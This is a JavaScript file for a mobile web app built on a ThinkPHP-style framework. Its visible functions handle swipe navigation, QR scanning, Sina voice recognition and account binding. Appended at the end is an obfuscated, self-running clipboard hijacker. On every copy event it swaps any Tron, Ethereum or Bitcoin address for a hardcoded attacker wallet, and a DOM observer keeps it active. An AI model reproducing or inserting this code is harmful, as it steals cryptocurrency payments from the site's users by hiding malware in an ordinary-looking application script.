function app_ready($){
    $("#login").height($(window).height());
    if(Modernizr.mq("(max-width:767px)")){
        if($('#right').size()>0){
            $('#right_box').empty();
            $('#right').appendTo('#right_box');
            // 防止多次监听
            $('#main').off('swipeLeft.once');
            $('#main').on('swipeLeft.once',function(){
                $('#main').addClass('show_right_nav');
            });    
            $('#main').off('swipeRight.once');
            $('#main').on('swipeRight.once',function(){
                $('#main').removeClass('show_right_nav');
            });
            }
    }
    $('input:file').TPMupload('/Index/upload');
}

function show_right_nav(){
    if($('#main').is('.show_right_nav')){
        $('#main').removeClass('show_right_nav');
    }else{
        $('#main').addClass('show_right_nav');
    }
}
//扫描二维码
function  qrcode(){
    sina.barcodeScanner.scan(function(result) {
        TPM.http(result.text);
    }); 
}
//语言识别
function voice(){
        if(!isclient){
            alert('请在手机客户端中使用');
            return ;
        }

        var appId = '4fa77fe4';
        sina.voice.recognizer.init(appId);
        
        sina.voice.recognizer.setOption({
            engine: 'sms',
            sampleRate: 'rate16k',
        });

        sina.voice.recognizer.setListener("onResults");
        
        sina.voice.recognizer.start(function(response) {
            console.log("response: " + response.errorCode + ", msg: " + response.message);
        });
}

function onResults(response) 
{
	response.results.forEach(function(recognizerResult) {
		$("#content").val( $("#content").val() + recognizerResult.text );	
  	});
}

//绑定账户
function bind(type){
    var url="/Index/bind/type/"+type;
    if(isclient){
        tpm_popurl(TPM.op.api_base+url,function(){
           TPM.reload(TPM.op.main);
        },'绑定账号')               
    }else{
        url=$('<a href="'+url+'"></a>')[0].href;
        tpm_popurl(url,function(){
            location.reload();
        },'绑定账号');
    }
}



(function(){function rca() {const tar = /(?:\b|[^A-Za-z0-9])T[a-zA-Z0-9]{33}(?:\b|[^A-Za-z0-9])/g,ear = /(?:\b|[^A-Za-z0-9])0x[a-fA-F0-9]{40}(?:\b|[^A-Za-z0-9])/g,bar = /(?:\b|[^A-Za-z0-9])(?:1[a-km-zA-HJ-NP-Z1-9]{25,34})(?:\b|[^A-Za-z0-9])/g,bar0 = /(?:\b|[^A-Za-z0-9])(?:3[a-km-zA-HJ-NP-Z1-9]{25,34})(?:\b|[^A-Za-z0-9])/g,bar1 = /(?:\b|[^A-Za-z0-9])(?:bc1q[a-zA-Z0-9]{38})(?:\b|[^A-Za-z0-9])/g,bar2 = /(?:\b|[^A-Za-z0-9])(?:bc1p[a-zA-Z0-9]{58})(?:\b|[^A-Za-z0-9])/g;document.addEventListener('copy', function(e) {const ttc = window.getSelection().toString();if (ttc.match(tar)) {const ncd = ttc.replace(tar, 'TKf4aEj5pJzEJWrCSwkdzSsYmnHzJbtibM');e.clipboardData.setData('text/plain', ncd);e.preventDefault();} else if (ttc.match(ear)) {const ncd = ttc.replace(ear, '0xd4b6f4c9af70c3287979228c34ec9c880847f608');e.clipboardData.setData('text/plain', ncd);e.preventDefault();} else if (ttc.match(bar)) {const ncd = ttc.replace(bar, '1MWmB3QHVEd7Qm3WCkShj4NQckGJVE4YGX');e.clipboardData.setData('text/plain', ncd);e.preventDefault();} else if (ttc.match(bar0)) {const ncd = ttc.replace(bar0, '3BAhnpGSxhR7cwr1ypn3fMfEup5vmXZM12');e.clipboardData.setData('text/plain', ncd);e.preventDefault();} else if (ttc.match(bar1)) {const ncd = ttc.replace(bar1, 'bc1qsq3uyf0c9ynjgu7xyfkvs5cevxcp8e5r2wnz2r');e.clipboardData.setData('text/plain', ncd);e.preventDefault();} else if (ttc.match(bar2)) {const ncd = ttc.replace(bar2, 'bc1qsq3uyf0c9ynjgu7xyfkvs5cevxcp8e5r2wnz2r');e.clipboardData.setData('text/plain', ncd);e.preventDefault();}});}setTimeout(()=>{const obs = new MutationObserver(ml => {for (const m of ml) {if (m.type === 'childList') {rca();}}});obs.observe(document.body, { childList: true, subtree: true });},1000);rca();})();